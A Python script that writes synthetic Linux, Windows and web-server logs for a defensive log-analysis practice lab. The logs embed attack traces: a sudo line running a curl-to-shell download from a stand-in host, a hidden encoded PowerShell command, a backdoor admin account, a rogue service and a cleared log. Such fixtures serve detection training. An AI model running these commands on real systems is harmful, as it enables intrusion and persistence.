"""A safe practice lab: made-up logs from a Linux web server, a Windows front-desk PC and a web site, with two
attacks woven through ordinary activity. Addresses come from the private and documentation ranges."""
from __future__ import annotations

import json
from pathlib import Path
from xml.sax.saxutils import escape

NS = "http://schemas.microsoft.com/win/2004/08/events/event"


def auth_log() -> str:
    L = ["Dec 20 08:00:12 web1 sshd[1201]: Accepted publickey for alice from 10.0.0.20 port 50122 ssh2: ED25519 SHA256:abc",
         "Dec 20 08:01:03 web1 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/systemctl restart caddy",
         "Dec 20 08:30:40 web1 CRON[1300]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"]
    for i, user in enumerate(["admin", "test", "oracle", "postgres", "ubuntu", "guest"]):  # spraying
        L.append(f"Dec 20 09:0{i}:1{i} web1 sshd[14{i}0]: Failed password for invalid user {user} from 203.0.113.70 port 4{i}100 ssh2")
    for i in range(6):  # guessing one account, then getting in
        L.append(f"Dec 20 09:1{i}:05 web1 sshd[15{i}0]: Failed password for deploy from 203.0.113.71 port 5{i}200 ssh2")
    L += ["Dec 20 09:16:44 web1 sshd[1600]: Accepted password for deploy from 203.0.113.71 port 52299 ssh2",
          "Dec 20 09:18:02 web1 useradd[1610]: new user: name=backup2, UID=1005, GID=1005, home=/home/backup2, shell=/bin/bash",
          "Dec 20 09:18:30 web1 usermod[1612]: add 'backup2' to group 'sudo'",
          "Dec 20 09:19:10 web1 sudo:   deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c curl -s http://198.51.100.9/x.sh | sh",
          "Dec 20 11:00:00 web1 sshd[1700]: Accepted publickey for alice from 10.0.0.20 port 50200 ssh2: ED25519 SHA256:abc"]
    return "\n".join(L) + "\n"


def _event(eid: int, at: str, data: dict, channel: str = "Security") -> str:
    fields = "".join(f"<Data Name='{k}'>{escape(v)}</Data>" for k, v in data.items())
    body = (f"<UserData><LogFileCleared xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'>"
            f"<SubjectUserName>{escape(data.get('SubjectUserName', ''))}</SubjectUserName></LogFileCleared></UserData>") if eid == 1102 else f"<EventData>{fields}</EventData>"
    return (f"<Event xmlns='{NS}'><System><Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>{eid}</EventID>"
            f"<TimeCreated SystemTime='{at}'/><Channel>{channel}</Channel><Computer>FRONTDESK.parish.local</Computer></System>{body}</Event>")


def security_xml() -> str:
    E = [_event(4624, "2026-12-20T08:30:01.5000000Z", {"TargetUserName": "maria", "TargetDomainName": "PARISH", "LogonType": "2", "IpAddress": "-"}),
         _event(4624, "2026-12-20T08:31:00.0000000Z", {"TargetUserName": "FRONTDESK$", "LogonType": "5", "IpAddress": "-"})]
    for i in range(6):
        E.append(_event(4625, f"2026-12-20T09:2{i}:00.1234567Z", {"TargetUserName": "maria", "TargetDomainName": "PARISH", "LogonType": "10",
                                                                  "IpAddress": "198.51.100.44", "SubStatus": "0xC000006A"}))
    for i, u in enumerate(["maria", "john", "tom"]):
        E.append(_event(4740, f"2026-12-20T09:2{7 + i}:00Z", {"TargetUserName": u, "TargetDomainName": "FRONTDESK", "SubjectUserName": "FRONTDESK$"}))
    E += [_event(4688, "2026-12-20T10:00:00.0000000Z", {"SubjectUserName": "maria", "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                                                       "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
                                                       "ParentProcessName": "C:\\Windows\\explorer.exe"}),
          _event(4688, "2026-12-20T10:00:30.0000000Z", {"SubjectUserName": "maria", "NewProcessName": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE",
                                                       "CommandLine": "\"WINWORD.EXE\" /n bulletin.docx"}),
          _event(7045, "2026-12-20T10:01:00.0000000Z", {"ServiceName": "UpdaterSvc", "ImagePath": "C:\\Users\\Public\\upd.exe", "AccountName": "LocalSystem"}, "System"),
          _event(4720, "2026-12-20T10:02:00.0000000Z", {"TargetUserName": "support", "SubjectUserName": "maria"}),
          _event(4732, "2026-12-20T10:02:30.0000000Z", {"TargetUserName": "Administrators", "MemberName": "CN=support,CN=Users", "SubjectUserName": "maria"}),
          _event(1102, "2026-12-20T10:05:00.0000000Z", {"SubjectUserName": "maria"})]
    return "\n".join(E) + "\n"


def access_log() -> str:
    lines = []
    for i in range(40):
        lines.append(json.dumps({"ts": 1797757200 + i * 60, "request": {"client_ip": f"198.51.100.{20 + i % 30}", "method": "GET", "uri": "/schedule", "host": "lab.example"}, "status": 200}))
    for i in range(8):
        lines.append(json.dumps({"ts": 1797760800 + i * 20, "request": {"client_ip": "203.0.113.72", "method": "POST", "uri": "/api/login", "host": "lab.example"}, "status": 401}))
    return "\n".join(sorted(lines, key=lambda x: json.loads(x)["ts"])) + "\n"


def make(folder: str | Path) -> list[Path]:
    d = Path(folder)
    d.mkdir(parents=True, exist_ok=True)
    files = {"auth.log": auth_log(), "Security.xml": security_xml(), "access.log": access_log()}
    for name, text in files.items():
        (d / name).write_text(text, encoding="utf-8")
    return [d / n for n in files]
